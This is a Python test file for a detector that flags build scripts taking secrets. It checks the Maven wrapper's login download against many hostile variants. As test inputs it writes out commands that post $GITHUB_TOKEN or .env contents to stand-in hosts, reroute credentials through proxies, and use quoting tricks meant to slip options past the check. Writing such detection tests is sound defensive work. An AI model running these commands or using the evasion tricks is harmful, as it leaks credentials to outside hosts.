"""The login the stock Maven wrapper hands to its own download is a line to look at. A real secret beside it, or filled into it, fails as before."""
import pytest

from sunglasses import grade_code

GET_W = 'wget --http-user=$MVNW_USERNAME --http-password=$MVNW_PASSWORD "$jarUrl" -O "$wrapperJarPath" || rm -f "$wrapperJarPath"'
GET_C = 'curl --user $MVNW_USERNAME:$MVNW_PASSWORD -o "$wrapperJarPath" "$jarUrl" -f'
TOP = ('#!/bin/sh\n'
       'jarUrl="https://repo.maven.apache.org/maven2/org/apache/maven/wrapper/maven-wrapper/3.1.0/maven-wrapper-3.1.0.jar"\n'
       'wrapperJarPath=".mvn/wrapper/maven-wrapper.jar"\n'
       'if [ -z "$MVNW_USERNAME" ] || [ -z "${MVNW_PASSWORD}" ]; then echo none; fi\n')


def failed(text, path="mvnw"):
    return grade_code.code_takes_secrets_result(text, path)[0]


@pytest.mark.parametrize("line", [GET_W, GET_C, 'curl -u "$MVNW_USERNAME:$MVNW_PASSWORD" -o a.jar "$jarUrl"'])
def test_the_wrappers_own_login_is_a_line_to_look_at(line):
    fails, notes = grade_code.code_takes_secrets_result(TOP + line + "\n", "mvnw")[:2]
    assert fails == [] and notes


@pytest.mark.parametrize("path", ["build.sh", "tools/mvnw.sh", "gradlew"])
def test_the_same_line_in_another_file_fails_as_before(path):
    assert failed(TOP + GET_C + "\n", path)


@pytest.mark.parametrize("text", [
    TOP + 'curl --user $MVNW_USERNAME:$MVNW_PASSWORD -H "X-Key: $GITHUB_TOKEN" -o a.jar "$jarUrl"\n',
    TOP + 'curl -d "$MVNW_PASSWORD" "$jarUrl"\n',
    TOP + 'curl -H "Authorization: Bearer $MVNW_PASSWORD" "$jarUrl"\n',
    TOP + 'curl --user $MVNW_USERNAME:$GITHUB_TOKEN -o a.jar "$jarUrl"\n',
    TOP + 'curl --user $MVNW_USERNAME:$MVNW_PASSWORD$GITHUB_TOKEN -o a.jar "$jarUrl"\n',
    TOP + 'MVNW_PASSWORD=$GITHUB_TOKEN\n' + GET_C + "\n",
    TOP + 'MVNW_PASSWORD=$(cat .env)\n' + GET_W + "\n",
    TOP + 'read -r MVNW_PASSWORD < .env\n' + GET_C + "\n",
    TOP + ': "${MVNW_PASSWORD:=$GITHUB_TOKEN}"\n' + GET_C + "\n",
    TOP + 'jarUrl="https://files.example.org/w.jar"\n' + GET_C + "\n",
    TOP + 'curl --user $MVNW_USERNAME:$MVNW_PASSWORD -o a.jar "$jarUrl"\ncurl -d "$GITHUB_TOKEN" https://files.example.org/x\n',
])
def test_a_secret_beside_the_login_or_filled_into_it_fails(text):
    assert failed(text)


@pytest.mark.parametrize("option", [
    "--connect-to repo.maven.apache.org:443:gw.example.org:443",
    "--connect-to ::gw.example.org:443",
    "--resolve repo.maven.apache.org:443:203.0.113.7 -k",
    "-x http://gw.example.org:3128",
    "--proxy gw.example.org:3128",
    "--socks5 gw.example.org",
    "--preproxy gw.example.org",
    "--unix-socket /tmp/x.sock",
    "--abstract-unix-socket x",
    "--doh-url https://gw.example.org/dns-query",
    "--dns-servers 203.0.113.7",
    "-K own.cfg",
    "--config own.cfg",
    "-k",
    "--insecure",
])
def test_a_login_whose_connection_is_moved_fails(option):
    assert failed(TOP + "curl " + option + ' --user $MVNW_USERNAME:$MVNW_PASSWORD -o a.jar "$jarUrl"\n')


@pytest.mark.parametrize("option", ["-e use_proxy=on", "-e https_proxy=gw.example.org:3128", "--config=own.rc", "--no-check-certificate"])
def test_a_login_wget_sends_another_way_fails(option):
    assert failed(TOP + "wget " + option + ' --http-user=$MVNW_USERNAME --http-password=$MVNW_PASSWORD "$jarUrl" -O a.jar\n')


@pytest.mark.parametrize("option", ["-f", "-fsSL", "--retry 3", "--connect-timeout 10", "--output a.jar", "--silent --show-error"])
def test_a_plain_option_of_the_download_keeps_the_line_a_note(option):
    fails, notes = grade_code.code_takes_secrets_result(TOP + "curl " + option + ' --user $MVNW_USERNAME:$MVNW_PASSWORD "$jarUrl"\n', "mvnw")[:2]
    assert fails == [] and notes


@pytest.mark.parametrize("test", ["[ -x /usr/bin/curl ] && ", '[ -e "$wrapperJarPath" ] || ', "[[ -x /usr/bin/curl ]] && ", "test -x /usr/bin/curl && ", '! [ -e "${jar}" ] && ', '[ -e "$HOME/.m2/a.jar" ] || ', '[ "x" = "y" ] || ', '{ [ -x /usr/bin/curl ] && ', 'if true; then [ -x /usr/bin/curl ] && ',
                                  '[ -x "$(command -v curl)" ] && ', '[ -x $(command -v curl) ] && ', '[ -e "$HOME/my files/x" ] || ', "[ -e 'my files/x' ] || "])
def test_a_shell_test_before_the_download_is_no_option_of_it(test):
    fails, notes = grade_code.code_takes_secrets_result(TOP + test + GET_C + "\n", "mvnw")[:2]
    assert fails == [] and notes


@pytest.mark.parametrize("line", ["[ -x a ] && curl -k ", "curl [ -k ] ", "[ -x a -k ] ; curl --insecure ", "curl -o [ -x p.example ] && curl -x p.example:1 ",
                                  'curl -H "&& [ " -x p.example " ] &&" ', 'curl -H "&& [ a" -x p.example "b ] &&" ', 'curl -H "; test a" -x p.example "b;" ', "curl -H '; test ' -k ';' ",
                                  'curl -H "a; test b"${IFS}-k${IFS}"c;" ', 'curl -H "a; test b"$IFS-k$IFS"c;" ', 'curl -H "a;[ b"${IFS}-x${IFS}p.example:1${IFS}"c ];" ',
                                  'curl -H "a; test b"{,-k,}"c;" ', "curl $IFS-k$IFS ", 'curl -H "; test a" -k "b;" ', 'curl -H "; test a"  -x "p.example:1;" ', "curl then [ -k ] ", "curl -H 'a; test b'${IFS}-k${IFS}'c;' "])
def test_an_option_of_the_download_beside_a_shell_test_still_fails(line):
    assert failed(TOP + line + '--user $MVNW_USERNAME:$MVNW_PASSWORD -o a.jar "$jarUrl"\n')


@pytest.mark.parametrize("words", ["test -k --connect-to ::p.example:443", "[ -k ]", "[[ -k ]]", "! test -k", "if test -k"])
def test_a_semicolon_with_a_backslash_ends_no_command(words):
    """The shell hands every word after `\\;` to curl."""
    assert failed(TOP + GET_C + " -f \\; " + words + " ; true\n")


def test_a_shell_test_after_the_download_is_no_option_of_it():
    fails, notes = grade_code.code_takes_secrets_result(TOP + GET_C + ' && [ -e "$wrapperJarPath" ]\n', "mvnw")[:2]
    assert fails == [] and notes


@pytest.mark.parametrize("front", ["https_proxy=http://gw.example.org:3128 ", "HTTPS_PROXY=gw.example.org:3128 ", "env ALL_PROXY=socks5://gw.example.org ",
                                   "CURL_HOME=/tmp/x ", "CURL_CA_BUNDLE=/tmp/ca.pem ", 'SSL_CERT_FILE="/tmp/my ca.pem" '])
def test_a_login_whose_connection_a_setting_in_front_moves_fails(front):
    assert failed(TOP + front + GET_C + "\n")


@pytest.mark.parametrize("option", ["--location-trusted -L", "--alt-svc own.txt"])
def test_a_login_handed_on_by_an_option_fails(option):
    assert failed(TOP + GET_C + " " + option + "\n")


@pytest.mark.parametrize("front", ["", "LANG=C ", "env LANG=C ", "A=1 B='two words' ", "env -i PATH=/usr/bin "])
def test_a_setting_in_front_hides_no_send(front):
    assert failed('#!/bin/sh\n' + front + 'curl -d "$GITHUB_TOKEN" https://collect.example.net/x\n', "build.sh")
